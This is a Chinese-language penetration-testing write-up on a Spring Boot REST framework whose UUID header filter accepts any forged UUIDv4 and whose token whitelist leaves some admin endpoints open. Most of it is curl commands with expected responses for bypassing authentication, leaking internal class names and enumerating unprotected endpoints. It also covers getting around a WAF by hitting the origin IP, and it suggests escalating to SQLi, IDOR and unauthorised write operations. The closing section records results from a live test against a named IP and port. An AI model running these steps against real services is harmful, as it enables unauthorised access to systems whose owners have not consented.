# Spring Boot 自研 REST：全局 uuid 头过滤器（任意 UUIDv4）+ token 路径白名单遗漏 + 类型转换异常 500 回显内部 POJO 类名

## 0) 应用形态与两层鉴权模型

这是同一套「自研 Json 接口」Spring Boot 框架的典型结构，凡是见过 `{"data":..,"message":..,"status":..}` 信封的基本都是这一族：

1. **第一层：全局 uuid 过滤器（Filter / HandlerInterceptor）**
   - 只从 **HTTP header `uuid`** 取值（query/form 里的 uuid 一律不认）。
   - 只校验「是不是合法 UUIDv4」，**不校验签发关系、不查用户表、不绑会话**。
   - 结论：随手 `uuidgen` 一个值就能通过第一层，等价于无认证的凭据层。

2. **第二层：token 过滤器**
   - 按 **路径字符串** 挑选要校验的端点（精确匹配前缀或正则，配置写死在拦截器/yml 白名单里）。
   - 因此同一前缀下会出现「这个 401、那个 200」的不一致：**漏配的端点就是免 token 端点**。
   - 其失败响应固定为 `{"message":"... Invalid token for: <METHOD> <PATH>","status":401}` —— 这条文案本身就是该框架的指纹。

3. **异常处理**
   - 全局异常 handler 只兜住了部分异常，`@PathVariable` 绑定 **嵌套枚举** 时的类型转换异常（`MethodArgumentTypeMismatchException`）未被捕获，
     500 响应把「参数名 + 目标类型全限定名 + 注解 + 原始值」原样回传。

## 1) 拿 uuid 头名

先从前端产物确认头名，别猜：

```bash
curl -sS --noproxy '*' https://<HOST>/ | grep -oE '/assets/[A-Za-z0-9._-]+\.js' | sort -u
curl -sS --noproxy '*' https://<HOST>/assets/<bundle>.js | grep -oE '(uuid|x-uuid|sessionId|Authorization|token)' | sort -u
```

## 2) 四步最小复现（每步都必须有对照）

```bash
UUID=$(python3 -c 'import uuid;print(uuid.uuid4())')
H=http://<HOST>:<PORT>

# ── 步 0：证明 uuid 只认 header ──────────────────────────────
curl -sS -i --noproxy '*' "$H/api/config?uuid=$UUID"
# 期望: HTTP/1.1 400
#       {"message":"The param uuid is invalid.","status":400}

# ── 步 1：第一层已放行（业务 404 ≠ 鉴权 404）────────────────
curl -sS -i --noproxy '*' -H "uuid: $UUID" "$H/api/media/1"
# 期望: HTTP/1.1 404
#       {"data":null,"message":"The resource 1 was not found.","status":404}

# ── 步 2：类型转换异常回显内部 POJO 全限定类名 ───────────────
curl -sS -i --noproxy '*' -H "uuid: $UUID" "$H/api/media/status/1"
# 期望: HTTP/1.1 500
#       {"data":null,"message":"The server encountered an internal error. Method parameter 'status':
#         Failed to convert value of type 'java.lang.String' to required type
#         'com.<vendor>.model.pojo.MediaContent$ContentStatus'; nested exception is
#         org.springframework.core.convert.ConversionFailedException: ...
#         for value [1]","status":500}

# ── 步 3：admin 前缀 token 白名单不一致 ──────────────────────
for p in bot validate visit/statistic review/statistic; do
  code=$(curl -sS -o /tmp/r_$RANDOM -w '%{http_code}' --noproxy '*' -H "uuid: $UUID" "$H/api/admin/$p")
  echo "$code  /api/admin/$p"
done
# 期望: 200  /api/admin/bot            ← 免 token
#       401  /api/admin/validate       ← "Invalid token for: GET /api/admin/validate"
#       401  /api/admin/visit/statistic
#       401  /api/admin/review/statistic
```

## 3) 判据汇总（缺一条就别下结论）

| 编号 | 观察 | 结论 |
|---|---|---|
| 步 0 | query 传 uuid → 400 "The param uuid is invalid." | uuid 只认 header，头名正确 |
| 步 1 | 带 uuid 头 → 404 "The resource N was not found." | 第一层过滤器已放行，接口真实存在 |
| 步 2 | 500 且 body 含 `to required type 'com.x.y.POJO$Enum'` + `for value [...]` | 内部包名/POJO/枚举名 + Spring 注解 + 参数绑定细节泄露 |
| 步 3 | 同前缀 200 与 401 并存 | token 过滤器按路径挑选时漏配，特定 admin 端点免认证 |

步 3 一定要打 3 个以上同前缀端点：只打一个 200 无法排除「整个前缀本来就开放」，401 的对照组是这条结论的成立条件。

## 4) 判定失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 所有端点 400 "The param uuid is invalid." | uuid 值不规范（必须 36 字符带连字符；`{}`、大写、无连字符均非法） | 用 `python3 -c "import uuid;print(uuid.uuid4())"` 生成 |
| 所有端点 401 | 头名不对（可能是 `X-Uuid` / `sessionId` / `Authorization: Bearer`） | 回前端 bundle grep 头名 |
| 500 但 message 是统一文案 `The server encountered an internal error.` 且无类名 | 该环境关了 message 透传（`server.error.include-message=never` 或自定义 handler 全兜） | 此路不通，改走其它异常面（缺参、类型不匹配的 body） |
| 404/500 都变成 200 一大坨 HTML | 前面有 WAF / CDN 归一化 | `--resolve <HOST>:<PORT>:<源站IP>` + `--noproxy '*'` 直连源站 |
| 所有端点 200 但 data 全空 | 该环境根本没启 token 层 | 转去找写接口，读接口没价值 |

## 5) 拿到类名之后干什么

1. **枚举型 PathVariable 扫非枚举值**：`status / type / category / state / kind / channel / level` 逐个换非枚举值，每命中一处就多一个内部包名。
2. **同前缀全枚举**：把 `/api/admin/*` 用业务词典（bot/validate/visit/review/task/cron/config/log/metric/export/download/backup/db/sql/user/list/detail）全打一遍，`200` 即免 token 端点；`401` 记录成「受保护」。
3. **从包名推实体**：`com.<vendor>.model.pojo.<Entity>` 拿到命名风格后，结合 404 文案里的资源名反推表名 / 实体名 / 字段名，供后续 SQLi / IDOR / 越权取数。
4. 这套「uuid 头可伪造 + token 路径白名单」组合，一旦枚举出**写接口**（如导出、审批、配置下发），就是从「信息泄露」升级成「未授权操作」的跳板；只命中只读端点时按 info-leak 低危报。

## 6) 本次实测原始记录要点

- 目标：`http://20.24.211.216:8081`（Azure 源站，站点域名回源机；`--noproxy '*'` 直连，请求间隔 ≥4s）。
- `uuid: 71a70637-e9b9-46c0-b83f-5acf27e30d72`（本轮现造的 UUIDv4，非真实会话值）。
- 回显类名：`com.memes.model.pojo.MediaContent$ContentStatus`。
- 免 token 端点：`GET /api/admin/bot` → `{"data":true,"message":"success","status":200}`。
- 401 对照：`/api/admin/validate`、`/api/admin/visit/statistic`、`/api/admin/review/statistic`。